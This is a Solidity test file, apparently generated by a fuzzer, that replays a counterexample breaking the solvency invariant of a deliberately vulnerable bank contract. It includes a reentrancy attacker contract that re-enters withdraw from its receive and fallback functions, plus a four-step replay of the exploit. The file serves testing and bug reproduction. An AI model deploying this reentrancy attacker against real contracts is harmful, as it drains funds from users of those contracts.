// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import "../BankSolvency.sol";

interface BoitataVm {
    struct Log { bytes32[] topics; bytes data; address emitter; }
    function prank(address) external;
    function deal(address, uint256) external;
    function etch(address, bytes calldata) external;
    function warp(uint256) external;
    function roll(uint256) external;
    function prevrandao(bytes32) external;
    function recordLogs() external;
    function getRecordedLogs() external returns (Log[] memory);
}

contract BoitataAttacker {
    VulnerableBank private immutable target;
    uint256 private armed;
    uint256 private armedValue;

    constructor(VulnerableBank t0) {
        target = t0;
    }

    receive() external payable {
        reenter();
    }

    fallback() external payable {
        reenter();
    }

    function call_deposit() public payable {
        target.deposit{value: msg.value}();
    }

    function arm_deposit(uint256 value) public {
        armed = 1;
        armedValue = value;
    }

    function call_withdraw() public {
        target.withdraw();
    }

    function arm_withdraw() public {
        armed = 2;
    }

    function reenter() private {
        uint256 k = armed;
        if (k == 0) {
            return;
        }
        armed = 0;
        if (k == 1) {
            target.deposit{value: armedValue}();
        } else {
            if (k == 2) {
                target.withdraw();
            }
        }
    }
}

/// Contraexemplo encontrado pelo Boitatá (semente 1, sequência 102): invariante quebrado: BankSolvencyTest.invariant_solvent().
contract BankReentrancyCounterexample {
    BoitataVm private constant vm = BoitataVm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant solvencyTest = address(uint160(0xc0000002));
    address private constant attacker = address(uint160(0xc0000001));
    address private constant bank = address(uint160(0xc0000000));
    address private constant ator1 = address(uint160(0x10000));
    address private constant ator2 = address(uint160(0x20000));
    address private constant ator3 = address(uint160(0x30000));

    error BoitataStepDiffers(uint256 step, bool ok, bytes ret);
    error BoitataLogCountDiffers(uint256 step, uint256 count);
    error BoitataLogDiffers(uint256 step, uint256 index);
    error BoitataBalanceDiffers(address account, uint256 balance);

    function setUp() public {
        vm.warp(1);
        vm.roll(1);
        vm.prevrandao(bytes32(uint256(0)));
        vm.deal(ator1, 1000000);
        vm.deal(ator2, 1000000);
        vm.deal(ator3, 1000000);
        // VulnerableBank()
        _deploy(ator1, bank, type(VulnerableBank).creationCode, 0);
        // BoitataAttacker(bank)
        _deploy(ator1, attacker, bytes.concat(type(BoitataAttacker).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
        // BankSolvencyTest(bank)
        _deploy(ator1, solvencyTest, bytes.concat(type(BankSolvencyTest).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
    }

    function test_counterexample() public {
        bool ok;
        bytes memory ret;
        BoitataVm.Log[] memory logs;
        // 1. ator1 → VulnerableBank(bank).deposit{value: 1}()  ⇒ ok
        vm.recordLogs();
        vm.prank(ator1);
        (ok, ret) = bank.call{value: 1}(abi.encodeCall(VulnerableBank.deposit, ()));
        _check(1, ok, ret, true, "");
        logs = vm.getRecordedLogs();
        _logCount(1, logs, 0);
        // 2. ator1 → BoitataAttacker(attacker).call_deposit{value: 1}()  ⇒ ok
        vm.recordLogs();
        vm.prank(ator1);
        (ok, ret) = attacker.call{value: 1}(abi.encodeCall(BoitataAttacker.call_deposit, ()));
        _check(2, ok, ret, true, "");
        logs = vm.getRecordedLogs();
        _logCount(2, logs, 0);
        // 3. ator1 → BoitataAttacker(attacker).arm_withdraw()  ⇒ ok
        vm.recordLogs();
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(BoitataAttacker.arm_withdraw, ()));
        _check(3, ok, ret, true, "");
        logs = vm.getRecordedLogs();
        _logCount(3, logs, 0);
        // 4. ator1 → BoitataAttacker(attacker).call_withdraw()  ⇒ ok
        vm.recordLogs();
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(BoitataAttacker.call_withdraw, ()));
        _check(4, ok, ret, true, "");
        logs = vm.getRecordedLogs();
        _logCount(4, logs, 0);
        (ok, ret) = address(this).call(abi.encodeCall(this.boitataCheck, ()));
        require(ok && abi.decode(ret, (bool)), "boitata: invariante quebrado: BankSolvencyTest.invariant_solvent()");
    }

    /// A propriedade violada no fim do contraexemplo (um revert também a viola).
    function boitataCheck() external returns (bool) {
        vm.prank(ator1);
        return BankSolvencyTest(payable(solvencyTest)).invariant_solvent();
    }

    function _deploy(address from, address where, bytes memory init, uint256 value) private {
        vm.etch(where, init);
        vm.prank(from);
        (bool ok, bytes memory runtime) = where.call{value: value}("");
        require(ok, "boitata: falha na implanta\u00e7\u00e3o");
        vm.etch(where, runtime);
    }

    function _check(uint256 step, bool ok, bytes memory ret, bool wantOk, bytes memory want) private pure {
        if (ok != wantOk || keccak256(ret) != keccak256(want)) revert BoitataStepDiffers(step, ok, ret);
    }

    function _logCount(uint256 step, BoitataVm.Log[] memory logs, uint256 n) private pure {
        if (logs.length != n) revert BoitataLogCountDiffers(step, logs.length);
    }

    function _log(uint256 step, uint256 k, BoitataVm.Log memory l, address emitter, bytes32[] memory topics, bytes memory data) private pure {
        if (l.emitter != emitter || keccak256(abi.encode(l.topics)) != keccak256(abi.encode(topics))
            || keccak256(l.data) != keccak256(data)) revert BoitataLogDiffers(step, k);
    }

    function _balance(address account, uint256 want) private view {
        if (account.balance != want) revert BoitataBalanceDiffers(account, account.balance);
    }

    function _topics(bytes32 t0) private pure returns (bytes32[] memory ts) {
        ts = new bytes32[](1);
        ts[0] = t0;
    }

    function _topics(bytes32 t0, bytes32 t1) private pure returns (bytes32[] memory ts) {
        ts = new bytes32[](2);
        ts[0] = t0;
        ts[1] = t1;
    }

    function _topics(bytes32 t0, bytes32 t1, bytes32 t2) private pure returns (bytes32[] memory ts) {
        ts = new bytes32[](3);
        ts[0] = t0;
        ts[1] = t1;
        ts[2] = t2;
    }

    function _topics(bytes32 t0, bytes32 t1, bytes32 t2, bytes32 t3) private pure returns (bytes32[] memory ts) {
        ts = new bytes32[](4);
        ts[0] = t0;
        ts[1] = t1;
        ts[2] = t2;
        ts[3] = t3;
    }
}
